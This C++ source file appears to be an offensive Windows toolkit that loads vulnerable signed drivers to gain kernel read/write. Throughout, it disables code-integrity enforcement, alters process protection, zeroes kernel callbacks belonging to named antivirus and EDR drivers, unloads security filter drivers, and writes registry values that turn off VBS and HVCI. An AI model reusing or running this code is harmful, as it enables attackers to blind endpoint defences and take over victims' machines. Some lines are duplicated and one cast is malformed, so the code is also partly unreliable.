#include "byovd.h"
#include "compat.h"
#include <winternl.h>
#include <softpub.h>
#include <wintrust.h>
#include <vector>
#include <string>
#include <cstring>

#pragma comment(lib,"wintrust.lib")
#pragma comment(lib,"crypt32.lib")

typedef NTSTATUS(NTAPI* tNtLoadDriver)(PUNICODE_STRING);
typedef NTSTATUS(NTAPI* tNtUnloadDriver)(PUNICODE_STRING);
typedef NTSTATUS(NTAPI* tNtQuerySystemInformation)(ULONG, PVOID, ULONG, PULONG);

static tNtLoadDriver pLoad;
static tNtUnloadDriver pUnload;
static tNtQuerySystemInformation pQsi;
static HANDLE g_dev = INVALID_HANDLE_VALUE;
const ByovdDrv* g_byovd = nullptr;
bool g_hvci = false, g_policy = false, g_blocklist = false;

// attestation-signed first; cross-signed only survive while policy is in audit
static const ByovdDrv kDrivers[] = {
    { L"winbrk.sys",   L"winbrk",   L"\\\\.\\WinBroker", 0x800, 0x804, T_ATTEST },
    { L"nseckrnl.sys", L"nseckrnl", L"\\\\.\\NSecKrnl",  0x222040, 0x222044, T_CROSS },
    { L"gdrv2.sys",    L"gdrv2",    L"\\\\.\\GIO",       0xC3502808, 0xC350280C, T_CROSS },
};

struct RW { ULONGLONG addr; ULONGLONG buf; ULONG size; ULONG pad; };

// ---------------------------------------------------------------- preflight
static DWORD RegDword(const wchar_t* sub, const wchar_t* val, DWORD def) {
    DWORD v = def, s = sizeof(v), t = REG_DWORD;
    if (RegGetValueW(HKEY_LOCAL_MACHINE, sub, val, RRF_RT_REG_DWORD, &t, &v, &s) != ERROR_SUCCESS) return def;
    return v;
}

bool ByovdPreflight() {
    pQsi = (tNtQuerySystemInformation)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtQuerySystemInformation");
    if (!pQsi) return false;

    PJ_CODEINTEGRITY_INFO ci{ sizeof(ci) };
    if (pQsi(PJ_SCI_CLASS, &ci, sizeof(ci), nullptr) >= 0)
        g_hvci = (ci.CodeIntegrityOptions & CODEINTEGRITY_OPTION_HVCI_KMCI_ENABLED) != 0;

    g_blocklist = RegDword(L"SYSTEM\\CurrentControlSet\\Control\\CI\\Policy",
                           L"VulnerableDriverBlocklistEnable", 1) != 0;

    // Driver Policy: audit {784C4414..} vs enforce {8F9CB695..}
    g_policy = false;
    wchar_t tmp[MAX_PATH]; GetTempPathW(MAX_PATH, tmp);
    std::wstring out = std::wstring(tmp) + L"citool.json";
    std::wstring c = L"cmd /c citool -lp -json > \"" + out + L"\" 2>nul";
    STARTUPINFOW si{ sizeof(si) }; PROCESS_INFORMATION pi{};
    si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    if (CreateProcessW(nullptr, c.data(), nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) { /* citool may be absent */ /* citool may be absent */
        WaitForSingleObject(pi.hProcess, 8000);
        CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
    HANDLE f = CreateFileW(out.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
    if (f != INVALID_HANDLE_VALUE) {
        char b[8192] = { 0 }; DWORD r = 0;
        ReadFile(f, b, sizeof(b) - 1, &r, nullptr); CloseHandle(f);
        std::string s(b, r);
        for (auto& ch : s) ch = (char)tolower((unsigned char)ch);
        if (s.find("8f9cb695") != std::string::npos) g_policy = true;
    }
    DeleteFileW(out.c_str());
    return true;
}

bool DrvSignatureClass(const std::wstring& path, DrvTrust* out) {
    *out = T_UNSIGNED;
    WINTRUST_FILE_INFO fi{};
    fi.cbStruct = sizeof(fi);
    fi.pcwszFilePath = path.c_str();
    WINTRUST_DATA wd{};
    wd.cbStruct = sizeof(wd);
    wd.dwUIChoice = WTD_UI_NONE;
    wd.fdwRevocationChecks = WTD_REVOKE_NONE;
    wd.dwUnionChoice = WTD_CHOICE_FILE;
    wd.pFile = &fi;
    wd.dwStateAction = WTD_STATEACTION_VERIFY;
    GUID g = WINTRUST_ACTION_GENERIC_VERIFY_V2;
    if (WinVerifyTrust(nullptr, &g, &wd) != ERROR_SUCCESS) { return true; }

    // cheap signer inspection
    HCERTSTORE st = nullptr; HCRYPTMSG msg = nullptr;
    DWORD enc = 0, cnt = 0;
    if (CryptQueryObject(CERT_QUERY_OBJECT_FILE, path.c_str(), CERT_QUERY_CONTENT_FLAG_PKCS7_SIGNED_EMBED,
                         CERT_QUERY_FORMAT_FLAG_BINARY, 0, &enc, nullptr, nullptr, &st, &msg, nullptr)) {
        DWORD sz = 0;
        if (CryptMsgGetParam(msg, CMSG_SIGNER_INFO_PARAM, 0, nullptr, &sz)) {
            std::vector<BYTE> b(sz);
            if (CryptMsgGetParam(msg, CMSG_SIGNER_INFO_PARAM, 0, b.data(), &sz)) {
                auto* si = (CMSG_SIGNER_INFO*)b.data();
                CERT_INFO ci{}; ci.Issuer = si->Issuer; ci.SerialNumber = si->SerialNumber;
                PCCERT_CONTEXT ctx = CertFindCertificateInStore(st, X509_ASN_ENCODING | PKCS_7_ASN_ENCODING,
                                                                0, CERT_FIND_SUBJECT_CERT, &ci, nullptr);
                if (ctx) {
                    wchar_t subj[512] = { 0 };
                    CertGetNameStringW(ctx, CERT_NAME_ISSUER_FLAG, 0, nullptr, subj, 512);
                    std::wstring s(subj);
                    for (auto& ch : s) ch = (wchar_t)towlower(ch);
                    // WHCP drivers are issued by Microsoft; the subject is the
                    // vendor either way, so classify on the issuer.
                    if (s.find(L"microsoft") != std::wstring::npos) *out = T_ATTEST;
                    else *out = T_CROSS;
                    CertFreeCertificateContext(ctx);
                }
            }
        }
    }
    if (msg) CryptMsgClose(msg);
    if (st) CertCloseStore(st, 0);
    return true;
}

bool ShouldLoadDriver() {
    if (!g_byovd) {
        // pick the first present driver whose class passes
        return true;
    }
    if (g_byovd->trust == T_ATTEST) return true;
    if (g_byovd->trust == T_CROSS) return !g_policy && !(g_hvci && g_blocklist);
    return !g_hvci;
}

// ---------------------------------------------------------------- load
static void EnablePriv() {
    HANDLE t; TOKEN_PRIVILEGES tp{};
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &t)) return;
    tp.PrivilegeCount = 1;
    LookupPrivilegeValueW(nullptr, SE_LOAD_DRIVER_NAME, &tp.Privileges[0].Luid);
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    AdjustTokenPrivileges(t, FALSE, &tp, 0, nullptr, nullptr);
    CloseHandle(t);
}

static void RegWrite(const std::wstring& svc, const std::wstring& img) {
    HKEY h; DWORD v;
    std::wstring k = L"SYSTEM\\CurrentControlSet\\Services\\" + svc;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, k.c_str(), 0, nullptr, 0,
                        KEY_SET_VALUE, nullptr, &h, nullptr) != ERROR_SUCCESS) return;
    RegSetValueExW(h, L"ImagePath", 0, REG_EXPAND_SZ, (BYTE*)img.c_str(), (DWORD)((img.size() + 1) * 2));
    v = 1; RegSetValueExW(h, L"Type",         0, REG_DWORD, (BYTE*)&v, 4);
    v = 3; RegSetValueExW(h, L"Start",        0, REG_DWORD, (BYTE*)&v, 4);
    v = 1; RegSetValueExW(h, L"ErrorControl", 0, REG_DWORD, (BYTE*)&v, 4);
    RegCloseKey(h);
}

static NTSTATUS DrvCall(bool load, const std::wstring& svc) {
    std::wstring reg = L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\" + svc;
    UNICODE_STRING us;
    us.Buffer = (PWSTR)reg.c_str();
    us.Length = us.MaximumLength = (USHORT)(reg.size() * 2);
    return load ? pLoad(&us) : pUnload(&us);
}

// probe every candidate: the loading process is not necessarily this one
bool ByovdAttachWait(DWORD ms) {
    ULONGLONG end = GetTickCount64() + ms;
    do {
        for (const auto& d : kDrivers) {
            HANDLE h = CreateFileW(d.device, GENERIC_READ | GENERIC_WRITE, 0, nullptr,
                                   OPEN_EXISTING, 0, nullptr);
            if (h != INVALID_HANDLE_VALUE) { g_dev = h; g_byovd = &d; return true; }
        }
        Sleep(250);
    } while (GetTickCount64() < end);
    return false;
}

bool ByovdLoad(const std::wstring& dir) {
    pLoad   = (tNtLoadDriver)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtLoadDriver");
    pUnload = (tNtUnloadDriver)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtUnloadDriver");
    if (!pLoad || !pUnload) return false;
    EnablePriv();

    for (int attempt = 0; attempt < 2; attempt++) {
        for (const auto& d : kDrivers) {
            std::wstring src = dir + L"\\" + d.file;
            if (GetFileAttributesW(src.c_str()) == INVALID_FILE_ATTRIBUTES) continue;

            DrvTrust t = T_UNSIGNED;
            DrvSignatureClass(src, &t);
            if (t == T_CROSS && g_policy) continue;
            if (t == T_UNSIGNED && g_hvci) continue;

            std::wstring dst = dir + L"\\" + d.svc + L".sys";
            if (!CopyFileW(src.c_str(), dst.c_str(), FALSE)) continue;
            SetFileAttributesW(dst.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
            RegWrite(d.svc, L"\\??\\" + dst);

            if (DrvCall(true, d.svc) >= 0) {
                g_byovd = &d;
                if (ByovdAttachWait(4000)) return true;
                DrvCall(false, d.svc);
                RegDeleteTreeW(HKEY_LOCAL_MACHINE,
                               (L"SYSTEM\\CurrentControlSet\\Services\\" + std::wstring(d.svc)).c_str());
                g_byovd = nullptr;
            } else {
                RegDeleteTreeW(HKEY_LOCAL_MACHINE,
                               (L"SYSTEM\\CurrentControlSet\\Services\\" + std::wstring(d.svc)).c_str());
            }
        }
        if (attempt == 0) {
            if (!KCioOff()) break;     // clear g_CiOptions, retry once
            Sleep(500);
        }
    }
    return false;
}

void ByovdUnload() {
    if (g_dev != INVALID_HANDLE_VALUE) { CloseHandle(g_dev); g_dev = INVALID_HANDLE_VALUE; }
    if (!g_byovd || !pUnload) return;
    DrvCall(false, g_byovd->svc);
    RegDeleteTreeW(HKEY_LOCAL_MACHINE,
                   (L"SYSTEM\\CurrentControlSet\\Services\\" + std::wstring(g_byovd->svc)).c_str());
    g_byovd = nullptr;
}

// ---------------------------------------------------------------- prims
// the three drivers do not share an IOCTL input layout; nseckrnl takes the
// user buffer first. Kept here so the header stays untouched.
static bool RwIoctl(DWORD code, ULONGLONG addr, ULONGLONG buf, DWORD len) {
    if (g_dev == INVALID_HANDLE_VALUE || !g_byovd) return false;
    struct A { ULONGLONG a; ULONGLONG b; ULONG n; ULONG p; } qa{ addr, buf, len, 0 };
    struct B { ULONGLONG b; ULONGLONG a; ULONG n; ULONG p; } qb{ buf, addr, len, 0 };
    bool swap = wcscmp(g_byovd->svc, L"nseckrnl") == 0;
    DWORD br = 0;
    return DeviceIoControl(g_dev, code, swap ? (void*)&qb : (void*)&qa, sizeof(qa),
                           nullptr, 0, &br, nullptr) != 0;
}
bool KRead(ULONGLONG addr, void* buf, DWORD len) {
    return RwIoctl(g_byovd ? g_byovd->ioctlRead : 0, addr, (ULONGLONG)buf, len);
}
bool KWrite(ULONGLONG addr, const void* buf, DWORD len) {
    return RwIoctl(g_byovd ? g_byovd->ioctlWrite : 0, addr, (ULONGLONG)buf, len);
}

// ---------------------------------------------------------------- modules
struct Mod { ULONGLONG base; ULONGLONG size; std::wstring name; };
static std::vector<Mod> Modules() {
    std::vector<Mod> v;
    ULONG n = 0;
    pQsi(11, nullptr, 0, &n);
    if (!n) return v;
    std::vector<BYTE> b(n + 0x4000);
    if (pQsi(11, b.data(), (ULONG)b.size(), &n) < 0) return v;
    ULONG cnt = *(ULONG*)b.data();
    struct E { PVOID Mapped; PVOID Image; ULONG Size; ULONG Flags; USHORT Idx, Ini, Cnt, Off; UCHAR Name[256]; };
    auto* e = (E*)(b.data() + 8);
    for (ULONG i = 0; i < cnt && i < 512; i++)
        v.push_back({ (ULONGLONG)e[i].Image, (ULONGLONG)e[i].Size,
                      std::wstring(e[i].Name, e[i].Name + strlen((char*)e[i].Name)) });
    return v;
}

ULONGLONG KBase() {
    for (auto& m : Modules()) {
        std::wstring s = m.name;
        for (auto& c : s) c = towlower(c);
        if (s.find(L"ntoskrnl") != std::wstring::npos) return m.base;
    }
    return 0;
}

static bool InMods(ULONGLONG a, const std::vector<Mod>& v, std::wstring* who) {
    for (auto& m : v)
        if (a >= m.base && a < m.base + m.size) { if (who) *who = m.name; return true; }
    return false;
}

// g_CiOptions in ci.dll: `mov rax,[rip+X] / mov [rip+Y],eax` in CiInitialize
bool KCioOff() {
    HMODULE c = LoadLibraryW(L"ci.dll");
    if (!c) return false;
    auto* dos = (PIMAGE_DOS_HEADER)c;
    auto* nt = (PIMAGE_NT_HEADERS)((PBYTE)c + dos->e_lfanew);
    BYTE* s = (BYTE*)c + IMAGE_FIRST_SECTION(nt)->VirtualAddress;
    DWORD len = nt->OptionalHeader.SizeOfImage - (DWORD)(s - (BYTE*)c);
    // CiInitialize: mov rax,[rip+X] / test eax,eax / mov [rip+Y],eax
    // g_CiOptions is the *second* rip-relative destination, not the first.
    for (DWORD i = 0; i + 32 < len; i++) {
        if (s[i] != 0x48 || s[i + 1] != 0x8B || s[i + 2] != 0x05) continue;
        for (DWORD j = i + 7; j + 10 < i + 40; j++) {
            if (s[j] != 0x89 || s[j + 1] != 0x05) continue;
            INT32 d = *(INT32*)(s + j + 2);
            ULONGLONG a = (ULONGLONG)(s + j + 6 + d);
            BYTE cur = 0;
            if (!KRead(a, &cur, 1) || cur == 0) continue;
            BYTE z = 0;
            if (KWrite(a, &z, 1) && KRead(a, &cur, 1) && cur == 0) return true;
        }
    }
    return false;
}

// ---------------------------------------------------------------- eprocess
struct PE1 { ULONG Tag; ULONG Pad; ULONGLONG Addr; SIZE_T Size; };
struct PE2 { ULONGLONG Addr; SIZE_T Size; ULONG Tag; ULONG Pad; };
struct POOL_INFO { SIZE_T Count; };

static ULONGLONG FindEprocess(DWORD pid, const wchar_t* image) {
    ULONG n = 0;
    pQsi(0x42, nullptr, 0, &n);
    if (!n) return 0;
    std::vector<BYTE> b(n + 0x10000);
    if (pQsi(0x42, b.data(), (ULONG)b.size(), &n) < 0) return 0;

    auto* pi = (POOL_INFO)b.data();
    char want[16] = { 0 };
    for (int i = 0; i < 15 && image[i]; i++) want[i] = (char)tolower((unsigned char)image[i]);
    size_t wl = strlen(want);
    BYTE* ent = b.data() + 8;

    // 0x42 is SystemBigPoolInformation: { Count; {Addr, Size, Tag, Pad}[] }.
    // The layout is fixed, so no autodetect.
    (void)sizeof(PE1);

    for (SIZE_T i = 0; i < pi->Count; i++) {
        auto* e = (PE2*)(ent + i * sizeof(PE2));
        ULONGLONG va = e->Addr; SIZE_T sz = e->Size; ULONG tag = e->Tag;
        if (tag != 'Proc' || sz < 0x400 || sz > 0x4000) continue;

        std::vector<BYTE> blk(sz);
        if (!KRead(va, blk.data(), (DWORD)sz)) continue;

        bool named = false;
        for (SIZE_T j = 0; j + wl < blk.size(); j++) {
            char c[16] = { 0 };
            for (size_t k = 0; k < wl; k++) c[k] = (char)tolower(blk[j + k]);
            if (!memcmp(c, want, wl)) { named = true; break; }
        }
        if (!named) continue;

        for (SIZE_T j = 0; j + 8 < blk.size() && j < 0x600; j++)
            if (*(DWORD*)(blk.data() + j) == pid) return va;
    }
    return 0;
}

// ---------------------------------------------------------------- protection
static const DWORD kProtOff[] = { 0x6CA, 0x6FA, 0x67A, 0x6B2, 0x87A };

bool KProtectPid(DWORD pid, const wchar_t* image) {
    // _EPROCESS.Protection offset is build-specific; only write on known builds.
    { RTL_OSVERSIONINFOW vi{sizeof(vi)}; auto rv=(LONG(WINAPI*)(PRTL_OSVERSIONINFOW))GetProcAddress(GetModuleHandleW(L"ntdll.dll"),"RtlGetVersion"); if (rv && rv(&vi)==0) { DWORD b=vi.dwBuildNumber; if (b < 19041 || b > 27000) return false; } }
    ULONGLONG ep = FindEprocess(pid, image);
    if (!ep) return false;
    HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!h) return false;
    bool done = false;
    for (DWORD off : kProtOff) {
        BYTE cur = 0;
        if (!KRead(ep + off, &cur, 1) || cur != 0) continue;
        BYTE want = 0x52;
        if (!KWrite(ep + off, &want, 1)) continue;
        PS_PROTECTION pp{};
        if (GetProcessInformation(h, ProcessProtectionInformation, &pp, sizeof(pp)) &&
            pp.Type == PsProtectedTypeProtected && pp.Signer == 5) { done = true; break; }
        BYTE z = 0; KWrite(ep + off, &z, 1);
    }
    CloseHandle(h);
    return done;
}

bool KUnprotectPid(DWORD pid, const wchar_t* image) {
    ULONGLONG ep = FindEprocess(pid, image);
    if (!ep) return false;
    for (DWORD off : kProtOff) {
        BYTE cur = 0;
        if (!KRead(ep + off, &cur, 1) || (cur & 0x07) == 0) continue;
        BYTE z = 0;
        if (!KWrite(ep + off, &z, 1)) continue;
        HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
        if (h) { CloseHandle(h); return true; }
        KWrite(ep + off, &cur, 1);
    }
    return false;
}

// ---------------------------------------------------------------- callbacks
static bool ExecRanges(ULONGLONG base, std::vector<std::pair<ULONGLONG, ULONGLONG>>& out) {
    BYTE hdr[0x1000] = { 0 };
    if (!KRead(base, hdr, sizeof(hdr))) return false;
    auto* dos = (PIMAGE_DOS_HEADER)hdr;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew > 0xF00) return false;
    auto* nt = (PIMAGE_NT_HEADERS)(hdr + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;
    auto* s = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, s++) {
        if (!(s->Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        out.push_back({ base + s->VirtualAddress, base + s->VirtualAddress + s->Misc.VirtualSize });
    }
    return !out.empty();
}

bool KUnlinkCallbacks() {
    ULONGLONG nb = KBase();
    if (!nb) return false;
    auto mods = Modules();
    if (mods.empty()) return false;

    std::vector<std::pair<ULONGLONG, ULONGLONG>> exec;
    for (auto& m : mods) {
        std::vector<std::pair<ULONGLONG, ULONGLONG>> r;
        if (ExecRanges(m.base, r)) exec.insert(exec.end(), r.begin(), r.end());
    }
    auto inExec = [&](ULONGLONG v) {
        for (auto& r : exec) if (v >= r.first && v < r.second) return true;
        return false;
    };

    // scan ntoskrnl writable, non-executable sections
    BYTE hdr[0x1000] = { 0 };
    if (!KRead(nb, hdr, sizeof(hdr))) return false;
    auto* dos = (PIMAGE_DOS_HEADER)hdr;
    auto* nt = (PIMAGE_NT_HEADERS)(hdr + dos->e_lfanew);
    auto* s = IMAGE_FIRST_SECTION(nt);

    int removed = 0;
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, s++) {
        if (!(s->Characteristics & IMAGE_SCN_MEM_WRITE)) continue;
        if (s->Characteristics & IMAGE_SCN_MEM_EXECUTE) continue;
        ULONGLONG a = nb + s->VirtualAddress;
        DWORD len = s->Misc.VirtualSize ? s->Misc.VirtualSize : s->SizeOfRawData;
        if (!len || len > 0x800000) continue;

        std::vector<BYTE> blk(len);
        if (!KRead(a, blk.data(), len)) continue;
        for (DWORD j = 0; j + 8 <= len; j += 8) {
            ULONGLONG v = *(ULONGLONG*)(blk.data() + j);
            if ((v & 7) || v < 0xFFFF000000000000) continue;
            if (!inExec(v)) continue;
            std::wstring who;
            if (!InMods(v, mods, &who)) continue;
            for (auto& c : who) c = towlower(c);
            if (who.find(L"ntoskrnl") != std::wstring::npos) continue;
            if (who.find(L"klif")==std::wstring::npos && who.find(L"klhk")==std::wstring::npos && who.find(L"bdfndisf6")==std::wstring::npos && who.find(L"trufos")==std::wstring::npos && who.find(L"wdFilter")==std::wstring::npos) continue;
            if (who.find(L"klif")==std::wstring::npos && who.find(L"klhk")==std::wstring::npos && who.find(L"bdfndisf6")==std::wstring::npos && who.find(L"trufos")==std::wstring::npos && who.find(L"wdFilter")==std::wstring::npos) continue;   // keep OS callbacks
            ULONGLONG z = 0;
            if (KWrite(a + j, &z, 8)) removed++;
        }
    }
    return removed > 0;
}

// ---------------------------------------------------------------- drivers
bool KUnloadDriverByName(const wchar_t* name) {
    if (!pUnload) return false;
    return DrvCall(false, name) >= 0;
}

int KFltUnregister(const wchar_t* name) {
    HMODULE m = LoadLibraryW(L"fltlib.dll");
    if (!m) return 0;
    typedef LONG (WINAPI* tUnr)(LPCWSTR);
    auto unr = (tUnr)GetProcAddress(m, "FilterUnload");
    if (!unr) return 0;
    return unr(name) == 0 ? 1 : -1;
}

// NOTE: HVCI/VBS is read at boot; this write is a reboot-required fallback, not a runtime bypass.
bool VbsOff() {
    DWORD z = 0, got = 1, sz = sizeof(got);
    const wchar_t* k1 = L"SYSTEM\\CurrentControlSet\\Control\\DeviceGuard\\Scenarios\\HypervisorEnforcedCodeIntegrity";
    const wchar_t* k2 = L"SYSTEM\\CurrentControlSet\\Control\\DeviceGuard";
    RegSetKeyValueW(HKEY_LOCAL_MACHINE, k1, L"Enabled", REG_DWORD, &z, 4);
    RegSetKeyValueW(HKEY_LOCAL_MACHINE, k1, L"Locked", REG_DWORD, &z, 4);
    RegSetKeyValueW(HKEY_LOCAL_MACHINE, k2, L"EnableVirtualizationBasedSecurity", REG_DWORD, &z, 4);
    if (RegGetValueW(HKEY_LOCAL_MACHINE, k1, L"Enabled", RRF_RT_REG_DWORD, nullptr, &got, &sz) != ERROR_SUCCESS)
        return false;
    return got == 0;
}